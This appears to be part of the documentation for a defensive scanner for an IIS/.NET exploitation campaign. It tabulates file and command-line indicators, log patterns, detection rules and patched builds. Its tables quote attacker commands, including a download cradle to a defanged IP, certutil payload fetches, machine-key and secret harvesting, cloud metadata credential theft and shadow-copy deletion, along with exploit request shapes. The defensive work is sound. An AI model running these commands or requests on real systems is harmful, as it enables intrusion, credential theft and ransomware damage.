| `C:\Windows\System32\svchost.<random>.exe` (`svchost.Wbrqd.exe`) | Weaxor ransomware binary with a fake process name (`NEM-RANSOM-001`) | 360 |
| Files ending `.wxx` | Encrypted by Weaxor; counted in Temp folders and web roots only (`NEM-RANSOM-001`) | 360 |
| Files ending `.sorry` or `.tmpab` | Renamed by ransomware in a second-wave case; counted like `.wxx` (`NEM-RANSOM-001`) | AW |
| New `.vb` / `.dll` in `Temporary ASP.NET Files` | Compiled exploit payload; already covered by section 9f and `NEM-ARTEX-002` | 360 |
| `client_console.exe` in `C:\Windows\Temp` | Program served by the attacking address and started | HL |
| `PotatoRun.exe`, `PotatoRun.exe.b64` in `C:\Windows\TEMP` | Privilege-escalation tool written in 15 base64 pieces and rebuilt with `certutil -decode` (any `*potato*.exe` in a command line counts for `NEM-ARTEX-004`) | HL |
| `nem_probe.txt`, `nn.txt`, `nms<digits>.txt` in Temp | Write probe and command output that is read back later | HL |
| `WebGrease.Ext.dll` in `C:\inetpub\wwwroot\bin` or Temp | HTTP-module backdoor; the real library is called `WebGrease.dll` | HL |
| `svchost.exe` in `C:\Windows\Temp` | The XMRig above (already a listed Temp name) | HL |
| `C:\inetpub\wwwroot\default_jsbg.ashx` | Encrypted web shell; Field Effect saw the write attempted and could not establish that it was created (update 8) | FE |
| `C:\ProgramData\winsvc.exe` | Variant E payload | FE |
| Scheduled tasks `WinComponent`, `WinUpdate`, `WinWatchdog` | Variant E persistence | FE |
| `WinComponent` value in HKLM/HKCU `...\CurrentVersion\Run` | Variant E persistence | FE |
| `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\WinComponent.lnk` | Variant E persistence | FE |
| `zoom.exe` + `WINMM.dll` in a `W<number>` folder under Temp | DLL side-loading | FE |
| `svchost.exe` in Temp, run with `--bypass` / `--nosb` | TDGate / Stratum relay | FE |
| `C:\Windows\Temp\svc.exe`, `p.ps1`, `gp.exe` (GodPotato), `iis2.exe`, `nm-helper.exe` | Payloads | FE |
| `%TEMP%\o`, `%TEMP%\e`, `%TEMP%\s.b64` | Command output / web shell staging | FE |
| `C:\Windows\Temp\o_<6 chars>.txt`, `KB<digits>.tmp`, `nmx_<8 hex>.txt`, `nem_<8 hex>.txt`, `hdbnljaf*` | Command output | FE, R7, SO |
| `C:\inetpub\wwwroot\w<8 hex>.aspx` (parameter `p`) | Web shell | FE |
| `zz_probe.txt` in web roots | Writable-directory probe | FE |
| `C:\Users\Public\AGHelper_x64.exe` | Hands-on tool | FE |
| `C:\ProgramData\netsvc\` (`netsvc.exe`, `config.json`) and a Defender exclusion for it | Second-wave miner | A, H |
| `C:\ProgramData\b.bat`, `C:\ProgramData\pwsh.exe` (a copy of PowerShell), `C:\ProgramData\b\p.ps1`, `C:\Windows\Temp\b.dat` | Loaders and stagers | K, A |
| `C:\ProgramData\.k-<ip>_443\` | Miner folder | A |
| `C:\ProgramData\WinHost\winhost.exe`, `C:\Users\Public\nvm.exe` | Implant and dropper | BD |
| `svchost.<5 random chars>.exe` in `C:\Windows\System32` (the real one is `svchost.exe`) | Ransomware, reported as Medium because the name pattern comes from one vendor | BD |
| `MARKEROK` in a command line | Printed after an egress check against `msftconnecttest.com` | BD |
| `C:\Users\Public\ws.b64`, `C:\Users\Public\pot.ps1` | Web shell staging | K |
| `m15.dll`, `netsrv.exe`, `FinalNimAgent.exe` | Payloads | H, A |
| `_vti_<6 hex>.aspx` in `aspnet_client`, `system_web`, `Config`, `App_Start` | Keyed web shells | H |
| `svc_<6 chars>.aspx`, `health.aspx` in the web root | Web shells | K |
| Scheduled task `MicrosoftEdgeUpdateTask<4 hex>`, `%Startup%\MicrosoftEdgeUpdate.cmd`, `<8 hex>_svc.cmd`, `%TEMP%\EdgeComponentStaging\` | Persistence (Python-based wave) | H |
| Local administrator named `svc_iis*` (hidden), created through GodPotato | Backdoor account | A |
| Microsoft Defender exclusions you did not add (`Get-MpPreference`) | Attacker folder excluded before download | A |
| `NEMESIIS-RCE:` / `X-NemesIIS` inside generated `.vb` source or `App_Web_*.dll` in `Temporary ASP.NET Files`; also the split marker `NEMESIIS-R` + `CE:`, `SPLOITUS-RCE:` and `_useLegacyPathHandling` (HL) | Public marker PoC compiled by the server | H, HL |
| `DoNotSanitizeCodeDomPragmaFileName`, `UseLegacySuspiciousPhysicalPathCheck` compatibility overrides | Can disable the fix's protections | TS |
| Run-key value `WinHealthMonitor` (user Run key; N-able gives no data) | RAT persistence (High by name, Moderate confidence) | NA |
| Files `o` and `e` in `%TEMP%` holding the labels `~~D~~` ... `~~END~~` | Output of the AD discovery command (only the labels are reported, never the content) | FE |
| `sh.aspx` in a web root, especially an Office Web Apps web root, with `srv.exe` activity | Web-shell placement attempt (`NEM-ARTEX-003`; the names alone are common) | MSB |
| `x64proc=` and `x64os=` in a new or changed web file, or in a compiled file in `Temporary ASP.NET Files` | Reply of a web shell placed under `/owa/auth` and `/Citrix/StoreWeb`. It also returns `identity=`, `domain=`, `user=`, `machine=`, `ver=`, `clr=` and `proc=w3wp:` (`NEM-SHELL-001`) | HR |
| Scheduled tasks `WinHostUpdate`, `WinHostBoot`; Run value `WinHost` (pointing to `C:\ProgramData\WinHost\winhost.exe`); `C:\ProgramData\WinHost\agent.exe` | WinHost implant persistence | EL |
| Scheduled task `WindowsTask` | Persistence. Medium: other software could use the name | EL |
| Scheduled tasks `ZV7HqjIjz5`, `ZV7HqjIjz5Svc`; Run value `suFvKXWtWck` | Persistence | A |
| Scheduled tasks `npp_<digits>` (at start-up) and `npp_<digits>m` (every 5 minutes), as SYSTEM | Notepad++ backdoor persistence | LV |
| `C:\ProgramData\MSAgent\npp.nzp` (with `pl\npp_*\notepad++.exe`), `C:\tempXLINK\`, `C:\inetpub\temp\lsass.dmp` | Backdoor package, command-output folder, LSASS dump (`pd.exe -accepteula -ma`) | LV |
| `nemesis_part_<NN>.txt`, `nemesis_collect.ps1`, `ps_7194d050.dat` in Temp | Files of the `nms` / `nc.ps1` stealer | A |
| `settings_prod_*.aspx` (EL), `nxw3b.aspx` (CY), `inject_memshell.aspx` (K), `win_upd.aspx` (SO telemetry) in a web root | Web shells | EL, CY, K, SO |
| Scheduled tasks `WinNetCacheSvc` (every 10 minutes, runs the backdoor with `--bypass`) and `WinNetCacheSvcBoot` (at start-up); Run value `WinNetCacheSvc` under HKCU | TdAgent backdoor persistence, confirmed in a sandbox | AW |
| `nwt.exe` in `%TEMP%`, `C:\Windows\Temp`, `C:\ProgramData` or `C:\Users\Public`; `tdup_trace.log` and `.X<6 hex>-u` (`.X19841f-u`, `.X83d322-u`) in Temp | The TdAgent backdoor (`nw2.exe` saved as `nwt.exe`), its trace log and marker files | AW |
| `resp1a2b3.aspx`, `nms_k7p.aspx` in a web root (exact names) | ASPX files exploit payloads tried to write | AW |
| `ant.aspx` in a web root (Medium: one vendor, a short name) | Reported AntSword-compatible web shell | AW |

## Command lines (children of w3wp.exe)

| Pattern | Context | Source |
|---|---|---|
| `vssadmin delete shadows`, `wmic shadowcopy delete`, `wbadmin delete catalog`, `bcdedit ... recoveryenabled no`, `cipher /w:`, `Disable-ComputerRestore` | Weaxor deletes shadow copies and restore points and wipes free space (`NEM-RANSOM-002`, High from any parent). 360 describes the behaviour; these are the usual Windows commands for it, not quoted from 360 | 360 |
| `net stop` / `sc stop` / `taskkill` of SQL Server and other databases, `wevtutil cl`, `Clear-EventLog`, `Set-MpPreference -Disable...`, `powercfg /setactive` High performance | Weaxor stops database services, clears logs (360: through the event-log API, so `NEM-RANSOM-003` also reads the cleared-log events), switches protection off and sets the High performance power plan (`NEM-RANSOM-002`: High from `w3wp.exe`, Medium otherwise) | 360 |
| `sqlservr.exe` starting `cmd.exe`, PowerShell or another script host | `xp_cmdshell` or an OLE / CLR procedure used by the SQL trojan (`NEM-SQL-001`) | 360 |
| `cmd /c echo NMS-<12 hex>,%COMPUTERNAME%,%USERNAME%,%PROCESSOR_ARCHITECTURE%` | Recon marker with a new ID per request | HL |
| `echo RCEM:[%COMPUTERNAME%] & ver`, output closed with `NEMESIIS-END` | Recon, read back later | HL |
| `whoami > %TEMP%\nms<digits>.txt 2>&1` | Command output kept for read-back | HL |
| `c"e""r""t""u""t""i""l" -"u""r""l""c""a""c""h""e" -split -f ...` | certutil with quotes between the letters, which `cmd.exe` drops. The script removes quotes and carets before it matches a command line | HL |
| `certutil ... WebGrease.Ext.dll` (port 8099 on the sender), `Invoke-WebRequest .../client_console.exe` | Payload downloads | HL |
| Monero wallet `88Qy822SRP82GzmPnGFga8D3sCKm4JkZnFAst46UEeaDaWDhdxQA8mp3G2Z3J2AU5yZmuPR6o4reBDDc2XghR6SASRve2s9` | Wallet of the dropped XMRig. Its config is built in, so the wallet only shows if a miner is started with it on the command line | HL |
| `cmd /c whoami&echo RCE:&set /a <8 digits>-1` | Variant A test | FE, R7 |
| `cmd.exe /c echo HG<8 hex> && whoami` | Variant B test | FE |
| `powershell -NoP -NonI -Exec Bypass -EncodedCommand` | Variant C probe | FE |
| `powershell.exe iex(irm('http:{0}{0}…'-f[char]47))` | Variant D | FE |
| `echo NEMESIIS-RCE:<id>-<host>$&whoami`, `echo NMT…`, `ENDNMSS`, `NEMESIIS-END`, `@@<10 hex>:<n>:B@@` | Tool markers | FE, R7 |
| `findstr /s /i /c:machineKey …\Config\*.config` + `reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s` | Machine key theft | FE, R7 |
| `appcmd.exe list config /section:system.web/machineKey`, `aspnet_regiis.exe -pd` / `-pdf system.web/machineKey`, `[MachineKeySection]::GetApplicationConfig()`, `AutoGenKeyV4` | Machine key discovery | H |
| `w3wp.exe` starting `vbc.exe` twice per request (and `vbc.exe` / `csc.exe` starting a shell) | Exploit compiles the injected code; normal apps also compile, so this is a lead only. The script reports `w3wp.exe` starting `vbc.exe` as Medium and `csc.exe` as Info (every C# site compiles pages, for example right after patching) | H, FE, SRA |
| `findstr /i "physicalPath" …\applicationHost.config` | Web root lookup | FE |
| `certutil -decode` / `certutil -urlcache -split -f` | Payload / web shell drop | FE |
| `(echo\|set /p=<base64>)` repeated | Chunked file upload | FE |
| `findstr /si /i /m "password … AWS_ACCESS_KEY_ID … DATABASE_URL"` | Secret harvesting | FE |
| `curl.exe` to `169.254.169.254` / `metadata.google.internal` | Cloud credential theft | FE |
| `netsh wlan show profiles` | Wi-Fi credential discovery | FE |
| `IEX ((new-object net.webclient).downloadstring('hxxp://38.33.137[.]165:30858/Wmdrb'))` | Cobalt Strike | R7 |
| One `cmd.exe` line from `w3wp.exe`: `hostname`, `%USERDOMAIN%` / `%USERDNSDOMAIN%`, `whoami`, `whoami /groups` filtered for `Domain Admins`, `net user /domain`, `net group "Domain Computers" /domain`, output sections labelled `~~D~~`, `~~DNS~~`, `~~W~~`, `~~DA~~`, `~~U~~`, `~~C~~`, `~~END~~`, output to `%TEMP%\o`, errors to `%TEMP%\e`, ending with `NEMESIIS-END` | AD discovery variant (update 9, 2026-12-11 23:20 UTC). Field Effect describes the parts; it does not print one literal command | FE |
| `cmd /c echo artex-7421` (framework name plus an intent number) | ARTEX execution marker | MSB |
| `ARTEX-P5-` status strings | May come from ARTEX or imitate it (FE); not attribution | FE |
| RAT owner GUID `63ea7e71-dffd-4f44-9e4f-198188f7e4ff`, header `X-Bot-Secret` | RAT command and control | NA |
| `nemesis_part_`, `NEM_C2`, `nms-6f2a91c4`, `nemesis_collect`, `ps_7194d050` (run with `PsRun`) | Strings of the `nms` / `nc.ps1` cloud-credential stealer | A, K |
| `NMSXMARK` (K), `__NEM_` (H), `__NO_WEBCONFIG__` (EL) | Tool markers | K, H, EL |
| `ARTEX-FLEET-REUSE`, `-DL`, `-DLERR`, `-PROC`, `-NET`, `-ERR` | ARTEX-style status lines (`NEM-ARTEX-001`); Cynet calls the ARTEX link suspected | CY |
| `WebConfigurationManager.GetSection("system.web/machineKey")` | Machine key read in PowerShell | H |
| `set /a <4 digits>+<4 digits>` | Execution check. Info unless `w3wp.exe` started it: any batch file can add numbers | H |
| `wmic process call create`, `([wmiclass]'Win32_Process').Create(`, `netsh winhttp show proxy`, `robocopy <share> NULL /L ... /BYTES`, `fsutil file createnew <file> 41943040` | Payload started through WMI (parent `WmiPrvSE.exe`, not `w3wp.exe`), proxy check, share sizing, a test file to time uploads. Medium, High from `w3wp.exe` | LV, EL |
| `nw2.exe`, `nwt.exe`, `7d7f94ffc8.ps1` | TdAgent loader download and the second-wave ransomware script | AW |
| Searches for HashiCorp Vault references and connection strings; access to `IPC`, `NETLOGON`, `SYSVOL` shares; local Azure Arc identity endpoint; PrintSpoofer, GodPotato | ARTEX post-exploitation (Microsoft gives no port or path for the Arc endpoint: the script matches the documented local endpoint `localhost:40342` and `IDENTITY_ENDPOINT`) | MSB |

Harvest-type commands (config reads, secret searches, archiving, uploads, domain discovery, cloud metadata) are
matched on every command on the host, so routine admin, backup and monitoring commands match them too. The script
rates them High when `w3wp.exe` started the command and Medium otherwise. Machine-key, credential-dumping and
potato privilege-escalation commands are always High. Domain discovery, domain share access, Vault searches and the
Azure Arc endpoint are everyday administration when a person runs them: Info unless `w3wp.exe` started them; so is
the `set /a` execution check.
Running `whoami` or `net user` is never on its own a sign of compromise.

## IIS logs

| Pattern | Context | Source |
|---|---|---|
| Unicode quotes and line separators in any form: decoded, `%e2%80%9c` / `%e2%80%9d` / `%ef%bc%82` / `%e2%80%a8` / `%e2%80%a9`, `%u201c`, or replaced by `?` | Exploit requests (IIS may log the decoded or substituted form). The script matches them in the URL path, where the exploit puts them; the same characters in a query string alone are ordinary traffic (a search for text pasted from a word processor) and are only one input to `NEM-HTTP-001` | FE, AW |
| Path starting `/:”,1)` (U+201D), or `/:?,1)` after substitution; also with a VB type suffix such as `,1S)` | Exploit requests | FE, H (suffix: a community log query) |
| Requests for an `.aspx`, `.ashx` or `.asmx` page under `WinSxS`, or any path with `aspnet_webadmin` | Public PoC | FE, AW |
| User-Agent `nemesiis-exec` | Exploit tool in the 360 cases (`NEM-HTTP-007`, Info / Low) | 360 |
| Headers `X-P` (a Base64 .NET assembly loaded with `Reflection.Assembly.Load`; about 50 requests over 35 WinSxS paths), `X-Cmd` (`CreateObject("WScript.Shell").Exec` of the header value), `X-Marker`, `X-NT` | Only visible as custom log fields (`NEM-HTTP-008`) | 360 |
| Mostly HTTP 500 responses | 360 saw mostly 500 responses on a host that was compromised: a 500 does not mean the attempt failed. The script never lowers a finding because of the status | 360 |
| User-Agents `nemesiis-go`, `nemesiis-go/1.0`, `nemesiis-cve-2026-142748-poc`, `nemesiis-9619`, `Sploitus.agency/1.0` | Exploit tools (`NEM-HTTP-007`; any `nemesis-` or `nemesiis-` name matches) | HL |
| Headers `X-C` (command; Lupovis saw it too), `X-F` (file to read back), `X-S: k7d2x` (module trigger), `X-Implant-Token`, reply header `X-NemesIIS` | Only visible as custom log fields (`NEM-HTTP-008`). `X-Token` (a public exploit) is not matched: applications use that name for their own tokens | HL, LV |
| User-Agent `iis-scan/1.0` | Scanner of the WinHost crew (`NEM-HTTP-007`, Info / Low) | LV |
| `c=<command>` in the query, such as `c=whoami+>+%TEMP%nms659634.txt` | Command passed in parameter `c` (Medium) | HL |
| `AppContextSwitches` / `_useLegacyPathHandling` in the URL | Payload that switches off legacy path handling from inside the worker process | HL |
| `..%20/` and `..?\..\` path tricks; U+0085 or `%c2%85`, and `%u2028` / `%u201c` style forms | Exploit path variants. HTTP.sys rejects `%u` forms with a 400 before IIS logs them, so they show up in HTTPERR | HL |
| A quote and line separator before `.aspx` answered with 500, where other missing pages give 404 | On a default IIS 10: look at the 500s first | HL |
| `...` (three or more dots) path segments, followed by `/` or `\`; stems of 250+ characters; very long runs of one character | Exploit requests | FE, H, AW |
| `Shared Sub New`, `HttpContext.Current`, `__ctrl` in the URL (spaces may appear as `+`) | VB source smuggled in the path | H, AW |
| VB directives in the URL: `#If`, `#Const`, `#End If`, `#ExternalSource`, also as `%23` (Medium) | Both December 9 exploit sources Field Effect compared sent `#If+P=0` and `#Const+P=1` with `Shared+Sub+New` and `Sub+R(__ctrl)`; Arctic Wolf shows the same frame ending in `#EndIf` | FE (update 8), AW |
| `X-VulTriggered` or `hackedhacked` in the URL (High) | Marker of the public PoC: the injected code sets `X-VulTriggered: True` or `X-Marker: hackedhacked` on the reply | AW |
| Probe paths `nemesiis-probe.aspx`, `NonexistantProbe.aspx.js`, `Probe.ashx`, `iisstart.htm.js` (Medium) | Targets of exploit probes; not necessarily files | AW |
| Reply header `X-VulTriggered`; headers `X-Proof`, `X-Whoami`, `X-Out` | Only visible as custom log fields (`NEM-HTTP-008`). `X-Rid` is not matched: applications use that name for request ids | AW |
| Requests to `w<8 hex>.aspx`, `_vti_<6 hex>.aspx`, `svc_<6>.aspx`, `settings_prod_*.aspx`, `nxw3b.aspx`, `inject_memshell.aspx`, `win_upd.aspx`, `resp1a2b3.aspx`, `nms_k7p.aspx` | Web shell use | FE, H, K, EL, CY, SO, AW |
| Requests to `ant.aspx` (Medium: one vendor, a short name) | Reported AntSword-compatible web shell | AW |
| Requests to `o_<6 chars>.txt` | Attacker reading command output back | FE, H |
| `NemesIIS` in a user agent | Public PoC tools (attackers can change it) | TS |

IIS may write spaces as `+`, replace Unicode with `?` and drop cookieless segments such as
`/(X(A))/`; use HTTPERR, proxy and WAF logs as well (FE). Status codes do not show whether an
attack worked.

OffSeq found 12 of 19 exploit attempts only in HTTPERR. The script reads HTTPERR from the folder
`ErrorLoggingDir` names (Microsoft Learn) and reports HTTPERR logging that is switched off. `.gz`
logs and the `.log` files inside a `.zip` are read in memory; `.bz2` is not.

## Behavioural detection rules (engineering heuristics)

These rules are **engineering heuristics**, not vendor signatures. Each looks for a *combination* of
features in a normalized IIS request, never a single generic keyword, and reports an
**ExploitationAttempt** - never confirmed execution. HTTP status is deliberately not an input (a 200
does not mean the attempt worked). Regular expressions run under a 2-second budget and fail closed,
so a crafted request cannot hang the scan. The matched labels are written to the `MatchedIndicators`
report column.

| Rule | Purpose | Fires when | Severity / Confidence | False-positive notes |
|---|---|---|---|---|
| NEM-HTTP-001 | VB.NET compilation injection | A conditional-compilation (`#If`/`#Const`/`#ExternalSource`) or `Shared Sub New` token **plus** >=1 of: Unicode control characters, an ASP.NET compile path (WinSxS, `Temporary ASP.NET Files`, `App_Code`, `default.aspx`, `logon.aspx`), or an evasion structure (traversal, cookieless, double-encoding) | Medium / Moderate | Needs the anchor token and >=2 indicators, so a URL that merely mentions one keyword does not fire |
| NEM-HTTP-002 | HTTP response manipulation | >=2 distinct server-side response calls (`HttpContext.Current.Response`, `Response.Headers/Write/Flush/End/AddHeader/AppendHeader/Clear`) in one request | Medium / Moderate | A single `Response.Write` in normal app code is ignored; two or more inside a request URL is abnormal |
| NEM-HTTP-003 | Calculated-output execution check | A response-writing or marker-header context **and** a large arithmetic expression carried in the request (the value is never evaluated) | High / High | A benign URL containing both a response call and multi-digit arithmetic is very unlikely |
| NEM-HTTP-004 | Cookieless traversal | A cookieless-session element `(X(...))` **plus** encoded/repeated traversal or repeated separators | Medium / Moderate | Cookieless ASP.NET alone does not fire; traversal must be present too |
| NEM-HTTP-005 | Suspicious ASP.NET target variation | >=3 of: WinSxS, an architecture token (`x86`/`amd64`/`wow64`), an ASP.NET target, repeated separators, or embedded VB source | Medium / Moderate | Requires three independent signals, to keep normal apps quiet |
| NEM-HTTP-006 | Dynamic response-marker header | A `Response.AddHeader/AppendHeader/Headers` call **and** a custom `X-...` marker header of any value | Medium / Moderate | Matches the behaviour (setting a custom header), not the specific `X-Marker` / `X-NemesIIS` names seen in telemetry, so it is not defeated by renaming them |
| NEM-HTTP-007 | Community-reported scanner User-Agent | The User-Agent names a NemesIIS tool: any `nemesis-` or `nemesiis-` name (`Nemesis-Killworld-Go`, `NemesIIS-Killworld-Go/1.0` (R7), `nemesiis-cve-2026-142748-weaponized`, `nemesiis-exec` (360), `nemesiis-go` (HL) and others) `Sploitus.agency` (HL) or `iis-scan/` (LV) | Info / Low | **Community-observed only.** User-Agents are trivially spoofed; this is context, never attribution. The benign Firefox/Chrome UAs reported alongside do not fire |
| NEM-HTTP-008 | Exploit or implant header logged | The site logs `X-Cmd` (NA, 360), `X-P`, `X-Marker`, `X-NT` (360), `X-C` (HL, LV), `X-F`, `X-S`, `X-Implant-Token`, `X-NemesIIS` (HL), `X-VulTriggered`, `X-Proof`, `X-Whoami` or `X-Out` (AW) as a custom field (`X-Cmd`, `cs(X-Cmd)`, `sc(X-NT)` and so on) and a request carries a value. Standard IIS logs do not record request headers: the coverage table then says "Not configured", and no finding is not a clean result | High / Moderate | A site that uses its own header with one of these names |
| NEM-CORR-001 | Related exploitation sequence | >=2 suspicious requests from one client IP within the correlation window (default 15 min, `-CorrelationMinutes`) | Medium, or High if the cluster contains a High request | Correlates by IP and time only; overlapping host-process telemetry is noted as timing overlap, not proof of causation. In-process execution can leave no child process |

### Host rules

| Rule | Purpose | Fires when | Severity / Confidence | False-positive notes |
|---|---|---|---|---|
| NEM-AD-001 | AD discovery with section labels (FE update 9) | >=2 of the labels `~~D~~` ... `~~END~~` in a command line (4688, Sysmon), a script block (4104) or an `o` / `e` output file; or one label next to a discovery command | 2+ labels: High, High confidence under `w3wp.exe`, Moderate otherwise. One label: Medium | FE: the labels do not appear in normal admin commands. Plain discovery commands without labels are only harvest context |
| NEM-ARTEX-001 | ARTEX-style execution marker | `artex-<2-6 digits>`, `ARTEX-P5-` or `ARTEX-FLEET-` (CY) in a command line or script block; also flags a service, task, Run value or running process that carries it | High; High confidence under `w3wp.exe` | Not attribution: the marker can be imitated. The word ARTEX on its own is not matched |
| NEM-ARTEX-002 | Compile-and-execute chain | `w3wp.exe` starts `vbc.exe`, and within 120 s the same `w3wp.exe` (by parent PID) or the compiler starts a shell or recon tool; an `App_Web_*.dll` written near that time is reported as observed, not observed, or not observable | High / Moderate (links inferred from PID and time) | The generic CVE-2026-142748 footprint (MSB); a compile alone is normal and does not fire |
| NEM-ARTEX-003 | Web-shell placement | `sh.aspx` in a web root, rated by how many agree: new in the window, Office Web Apps web root, `srv.exe` (or a command naming `sh.aspx`) seen | Medium / Low (none) to High / High (all three) | Both names are common |
| NEM-ARTEX-004 | Post-exploitation reconnaissance | Vault references, `IPC` / `NETLOGON` / `SYSVOL` share access, the local Azure Arc identity endpoint, potato tools (any `*potato*.exe`, HL) (harvest categories) | High from `w3wp.exe`; potato tools always High; the rest Info otherwise | Everyday admin work when a person runs it |
| NEM-AUDIT-001 | Carrier read, then compile (H) | Event 4663: `w3wp.exe` reads WinSxS `default.aspx`, then within 10 s in the same logon session `w3wp.exe` or `vbc.exe` writes `App_Web_*.dll`, `.vb`, `.cmdline` or `.rsp` under `Temporary ASP.NET Files` | High / High, `ExploitationAttempt` | Needs file auditing (SACLs) on both paths; most servers have none. The read alone stays a High finding as in 2.x; Huntress rates it Medium |
| NEM-AUDIT-002 | ASP.NET compiler writes (H) | Event 4663: `w3wp.exe` or `vbc.exe` writes (`%%4417`, `%%4418`) generated code under `Temporary ASP.NET Files`; one summary with the count and the time range | Medium / Low | A normal first compile after a deploy or recycle writes the same files: compare the times with the requests in the IIS log |
| NEM-AUDIT-003 | ASP.NET key registry read (H) | Event 4663 on a key under `\Microsoft\ASP.NET\` read by `reg.exe`, `powershell.exe` or `pwsh.exe` (query a value `%%4416`, enumerate subkeys `%%4419`) | Medium / Moderate; at most 50 rows | Needs registry auditing on the key. `w3wp.exe` reading its own keys is normal and not matched; other tools are not matched |
| NEM-AV-001 | Microsoft Defender names (MSB; Microsoft 2022) | A Defender detection in the window whose name Microsoft gave this campaign (`Exploit:Script/IISNemes.*`, `Behavior:Win32/SuspSharePointInstance.G`, `SharePointLoadShell.G`), CVE-2026-105519 (`Exploit:Win32/IISMemLeak.*`, `Exploit:Script/IISLeak.*`) or IIS module backdoors and web shells (`Backdoor:MSIL/SuspIISModule.*`, `OWAStealer.*`, `GodZillaMod.*`, `Godzela`, `Behavior:Win32/SuspGacInstall.*`, `Trojan:Win32/WebShellTerminal`) | NemesIIS and backdoor names: High / Moderate; CVE-2026-105519: Medium / Moderate. Other detections stay Medium without a rule ID | The backdoor and web-shell names are classes, not NemesIIS attribution |
| NEM-CACHE-001 | Exploit breakout in the compile cache (H, EL) | In `Temporary ASP.NET Files` or a site's `<compilation tempDirectory>`, written in the window: a `.vb` file with the carrier path, `Shared Sub New` writing the response, a U+2028 line break, a curly quote and two of `#If P=0`, `Sub R(__ctrl)`, `#Const P=1`, `#EndIf` (UTF-8 or UTF-16); or a `.compiled` record whose `virtualPath` closes the VB directive (`",1)` or `&quot;,1)`, a type suffix allowed) and then breaks the line (U+2028, U+2029, U+0085 or an escaped line feed) | High / High, `PotentialExecutionArtifact` | Only finds files that still exist: the cache is cleared on recycle or redeploy, so an empty cache proves nothing. Generated DLL hashes are not stable and are not used |
| NEM-RAT-001 | RAT command and control (NA) | The owner GUID (High confidence) or `X-Bot-Secret` (Moderate) in a command line or script block; also flags a service, task, Run value or running process that carries them | High | `bots/register` alone is not matched (common path) |
| NEM-HASH-001 | Known malicious file | SHA-256 matches a listed hash | High / High, `ConfirmedArtifact` | Confirms the file, not the vulnerability used |
| NEM-NET-001 | Network indicator | Connection, DNS, hosts file or firewall log entry for a listed IP or domain | High / Moderate; `filebin.net`, `files.catbox.moe` or a scanner IP on a shared range (360, HL) alone: Medium / Low | Addresses change hands |
| NEM-PERSIST-001 | Run-key indicator name | Run value `WinComponent`, `WinHealthMonitor`, `WinHost` (EL), `suFvKXWtWck` (A) or `WinNetCacheSvc` (AW) | High / Moderate | Name only |
| NEM-RANSOM-001 | Ransomware artefacts (360, AW) | `svchost.<random>.exe` in System32 or SysWOW64; files ending `.wxx` (Weaxor), `.sorry` or `.tmpab` (AW) in Temp folders or web roots | Fake svchost: High / Moderate (its hash is checked too); extensions: High / High | Windows never uses a dotted `svchost` name; the extensions are only looked for where the script already walks |
| NEM-RANSOM-002 | Ransomware preparation (360) | Shadow copy or backup deletion; database service stop, log clearing, Defender switched off or the High performance power plan (harvest categories) | Deletion: High from any parent; tampering: High from `w3wp.exe`, Medium otherwise | Admins stop SQL Server and clear logs during maintenance |
| NEM-RANSOM-003 | Logs cleared, protection off (360) | System 104 / Security 1102 (a log was cleared), Defender 5001 / 5010 / 5012 (protection switched off) | Medium; High when two or more different logs are cleared within 10 minutes | Admins clear a log now and then |
| NEM-SHELL-001 | Web shell reply fields (HR) | A web file new or changed in the window, or a compiled file in `Temporary ASP.NET Files` written in the window, contains both `x64proc=` and `x64os=` (ASCII or UTF-16) | High / Moderate | Older web files are not read, so a shell placed before the window is missed. A diagnostics page that prints these two names would fire |
| NEM-SQL-001 | SQL Server command execution (360) | `sqlservr.exe` starts a shell or script host; Application 15457 switches `xp_cmdshell`, `Ole Automation Procedures`, `clr enabled` or `external scripts enabled` from 0 to 1 | Shell: High / Moderate; option: Medium / Moderate | Some admin tools use `xp_cmdshell` |

The behavioural rules are derived from publicly reported NemesIIS behaviour (Field Effect, Huntress,
Rapid7, TrustedSec and others in [SOURCES.md](SOURCES.md)) but are the project's own detection
logic, meant to catch variations of the observed attacks rather than a fixed payload. Tune or
disable an individual rule if a specific application trips it.

## Event IDs

| Event | Meaning |
|---|---|
| Security 4688 / Sysmon 1 | Process started by `w3wp.exe` |
| Security 4663 | `w3wp.exe` read WinSxS `default.aspx` (FE); compiler writes in `Temporary ASP.NET Files` and `reg.exe` or PowerShell reading the ASP.NET key registry (`NEM-AUDIT-001` to `003`, H). Needs file and registry auditing set beforehand |
| Security 4720 / 4732 | Local account created (`svc_iis*` is an IoC) / member added to Administrators or Remote Desktop Users (A) |
| System 7045 / Security 4697 | Service installed |
| Security 4698 / TaskScheduler 106 | Scheduled task created |
| PowerShell 4104 | Script block (download cradles, harvesting) |
| Application 1316 | ViewState verification failed (forged ViewState with stolen/old key). One row per source address; Info when all its failures fall within 24 hours after the machine key last changed (EL) |
| System 104 / Security 1102 | An event log was cleared (`NEM-RANSOM-003`) |
| Defender 5001 / 5010 / 5012 | Real-time protection or scanning switched off (`NEM-RANSOM-003`) |
| Application 15457 | SQL Server option changed: `xp_cmdshell` and similar switched on (`NEM-SQL-001`) |
| Application 1309 | ASP.NET error "Cannot use a leading .. to exit above the top directory": the exploit's traversal reached ASP.NET (HL, citing a public IOC set). One summary, Medium / Low; High when a listed IP sent it. English message text only |

## Fixed versions (December 8, 2026)

From Microsoft's MSRC update guide (revision 2.1). The file build is the reliable check; some KBs
never show in the installed-update list, and an installed update only counts after a restart.

| .NET Framework | Fixed `System.Web.dll` build |
|---|---|
| 3.5 | 2.0.50727.8990 (Server 2016 / Win10 1607), .9077 (Server 2019 / Win10 1809), .9192 (Server 2022 and later, Win10 21H2+, Win11) |
| 4.6.2 – 4.7.2 | 4.7.4152.0 |
| 4.8 | 4.8.4813.0 |
| 4.8.1 | 4.8.9366.0 (4.8.10011.0 on Windows 11 26H2) |

| Windows | .NET 3.5 and 4.6.2–4.7.2 | .NET 3.5 and 4.7.2 | .NET 3.5 and 4.8 | .NET 3.5 and 4.8.1 |
|---|---|---|---|---|
| Server 2016, Win10 1607 | KB5134786 | | KB5137295 (4.8 only) | |
| Server 2019, Win10 1809 | KB5137290 (4.6.2–4.7.2) | KB5137290 | KB5137289 | |
| Server 2022 | | | KB5137287 | KB5137284 |
| Server 2025 | | | | KB5137282 |
| Win10 21H2 / 22H2 | | | KB5137288 | KB5137285 |
| Win11 23H2 | | | | KB5137286 (no longer in MSRC's list on 2026-12-11; still a valid fix if installed) |
| Win11 24H2 / 25H2 | | | | KB5137282 |
| Win11 26H1 | | | | KB5137297 (4.8.1), KB5138063 (3.5) |
